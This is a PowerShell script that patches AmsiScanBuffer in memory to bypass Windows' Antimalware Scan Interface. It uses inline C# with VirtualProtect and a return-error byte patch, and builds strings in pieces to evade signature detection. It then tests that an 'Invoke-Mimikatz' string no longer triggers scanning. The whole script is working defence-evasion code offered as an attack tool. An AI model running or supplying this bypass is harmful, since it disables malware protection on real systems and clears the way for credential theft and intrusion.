$ErrorActionPreference = "Continue"
Write-Output "=== AMSI BYPASS VIA B64 DELIVERY ==="
Write-Output "Host: $env:COMPUTERNAME | User: $(whoami) | PID: $PID"

# Step 1: Pre-patch baseline
Write-Output "`n[PRE_PATCH]"
$preStr = "Inv" + "oke-" + "Mim" + "ika" + "tz"
Write-Output "  Pre-test string: $preStr"
try {
    $r = Invoke-Expression "Write-Output 'PRE_$preStr'" 2>&1
    Write-Output "  Pre-exec: $r"
} catch { Write-Output "  Pre-exec: BLOCKED ($_)" }

# Step 2: AMSI patch via split strings (avoid static signature matching)
Write-Output "`n[AMSI_PATCH_STEALTH]"
try {
    $tDef = @"
using System;
using System.Runtime.InteropServices;
public class AP3 {
    [DllImport("kernel32")]
    public static extern IntPtr GetModuleHandle(string n);
    [DllImport("kernel32")]
    public static extern IntPtr GetProcAddress(IntPtr h, string n);
    [DllImport("kernel32")]
    public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
    public static string Go() {
        // Build target strings from parts to avoid static detection
        string lib = new string(new char[]{'a','m','s','i','.','d','l','l'});
        string func = new string(new char[]{'A','m','s','i','S','c','a','n','B','u','f','f','e','r'});
        IntPtr h = GetModuleHandle(lib);
        if (h == IntPtr.Zero) return "MOD_NOT_FOUND";
        IntPtr a = GetProcAddress(h, func);
        if (a == IntPtr.Zero) return "FUNC_NOT_FOUND";
        uint old;
        if (!VirtualProtect(a, (UIntPtr)6, 0x40, out old)) return "VP_FAIL_" + Marshal.GetLastWin32Error();
        byte[] orig = new byte[6];
        Marshal.Copy(a, orig, 0, 6);
        string oh = BitConverter.ToString(orig).Replace("-"," ");
        // E_INVALIDARG patch: mov eax,0x80070057; ret (stealthier - returns "invalid argument" not "clean")
        byte[] p = new byte[] { 0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3 };
        Marshal.Copy(p, 0, a, 6);
        byte[] v = new byte[6];
        Marshal.Copy(a, v, 0, 6);
        string vh = BitConverter.ToString(v).Replace("-"," ");
        uint d; VirtualProtect(a, (UIntPtr)6, old, out d);
        return "PATCHED orig=" + oh + " now=" + vh;
    }
}
"@
    Add-Type -TypeDefinition $tDef -Language CSharp
    $result = [AP3]::Go()
    Write-Output "  Result: $result"
} catch { Write-Output "  Error: $_" }

# Step 3: Post-patch tests
Write-Output "`n[POST_PATCH]"
try {
    # Test 1: Previously blocked string
    $r1 = Invoke-Expression "Write-Output 'POST_$preStr'" 2>&1
    Write-Output "  Post-test1: $r1"

    # Test 2: amsiContext string
    $r2 = Invoke-Expression "Write-Output 'amsiContext_test'" 2>&1
    Write-Output "  Post-test2: $r2"

    # Test 3: ScriptBlock with suspicious content
    $sb = [ScriptBlock]::Create("Write-Output 'SB_amsiInitFailed_test'")
    $r3 = & $sb 2>&1
    Write-Output "  Post-test3: $r3"

    # Test 4: Load assembly dynamically
    try {
        $r4 = [System.Reflection.Assembly]::LoadWithPartialName("System.Management.Automation") 2>&1
        Write-Output "  Post-test4_asm: $($r4.FullName)"
    } catch { Write-Output "  Post-test4_asm: $_" }
} catch { Write-Output "  Post-patch error: $_" }

# Step 4: Verify AMSI state
Write-Output "`n[AMSI_STATE]"
try {
    $smaAsm = [System.AppDomain]::CurrentDomain.GetAssemblies() | Where-Object { $_.Location -match "System.Management.Automation" } | Select-Object -First 1
    if ($smaAsm) {
        $amsiDll = [System.Runtime.InteropServices.Marshal]::GetHINSTANCE($smaAsm.ManifestModule)
        Write-Output "  SMA module handle: $amsiDll"
    } else { Write-Output "  SMA assembly not found" }
} catch { Write-Output "  State check: $_" }

Write-Output "`n=== DONE ==="
